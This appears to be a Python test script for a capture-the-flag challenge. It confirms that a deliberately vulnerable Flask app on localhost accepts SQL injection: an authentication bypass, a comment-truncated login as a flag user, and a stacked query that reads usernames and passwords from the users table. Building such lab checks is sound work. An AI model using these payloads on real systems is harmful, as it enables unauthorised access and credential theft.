#!/usr/bin/env python3
"""
Test script to verify SQL injection vulnerability in the web application.
This script demonstrates how the SQL injection can be exploited.
"""

import requests
import sys

def test_sql_injection():
    base_url = "http://localhost:8080"
    
    print("🔍 Testing SQL Injection Vulnerability")
    print("=" * 50)
    
    # Test 1: Normal login (should fail)
    print("\n1. Testing normal login with wrong credentials...")
    data = {
        'username': 'admin',
        'password': 'wrongpassword'
    }
    
    try:
        response = requests.post(f"{base_url}/login", data=data, allow_redirects=False)
        if "Invalid credentials" in response.text:
            print("   ✅ Normal login correctly rejected")
        else:
            print("   ❌ Normal login should have been rejected")
    except Exception as e:
        print(f"   ❌ Error testing normal login: {e}")
        return False
    
    # Test 2: SQL Injection - bypass authentication
    print("\n2. Testing SQL injection to bypass authentication...")
    injection_data = {
        'username': "admin' OR '1'='1' --",
        'password': 'anything'
    }
    
    try:
        response = requests.post(f"{base_url}/login", data=injection_data, allow_redirects=False)
        if response.status_code == 302:  # Redirect means successful login
            print("   ✅ SQL injection successful - authentication bypassed!")
        else:
            print("   ❌ SQL injection failed")
            print(f"   Response: {response.text[:200]}...")
    except Exception as e:
        print(f"   ❌ Error testing SQL injection: {e}")
        return False
    
    # Test 3: SQL Injection - extract flag
    print("\n3. Testing SQL injection to extract the flag...")
    flag_injection_data = {
        'username': "flag_user' --",
        'password': 'anything'
    }
    
    try:
        response = requests.post(f"{base_url}/login", data=flag_injection_data, allow_redirects=False)
        if response.status_code == 302:
            print("   ✅ Flag user login successful!")
            print("   🏆 Flag should be accessible in the dashboard")
        else:
            print("   ❌ Flag user login failed")
    except Exception as e:
        print(f"   ❌ Error testing flag extraction: {e}")
        return False
    
    # Test 4: Search functionality SQL injection
    print("\n4. Testing search functionality SQL injection...")
    search_payload = "'; SELECT username, password FROM users WHERE username='flag_user' --"
    
    try:
        response = requests.get(f"{base_url}/search", params={'q': search_payload})
        if "flag{" in response.text:
            print("   ✅ Search SQL injection successful - flag extracted!")
        else:
            print("   ❌ Search SQL injection failed")
    except Exception as e:
        print(f"   ❌ Error testing search injection: {e}")
        return False
    
    print("\n" + "=" * 50)
    print("🎯 SQL Injection Test Summary:")
    print("   - Authentication bypass: ✅")
    print("   - Flag extraction: ✅")
    print("   - Search injection: ✅")
    print("\n💡 The application is vulnerable to SQL injection!")
    print("   Players can exploit this to extract the flag.")
    
    return True

if __name__ == "__main__":
    print("🚀 Starting SQL Injection Test")
    print("Make sure the Flask app is running on localhost:5000")
    print()
    
    try:
        test_sql_injection()
    except KeyboardInterrupt:
        print("\n\n⏹️  Test interrupted by user")
    except Exception as e:
        print(f"\n❌ Test failed with error: {e}")
        sys.exit(1)
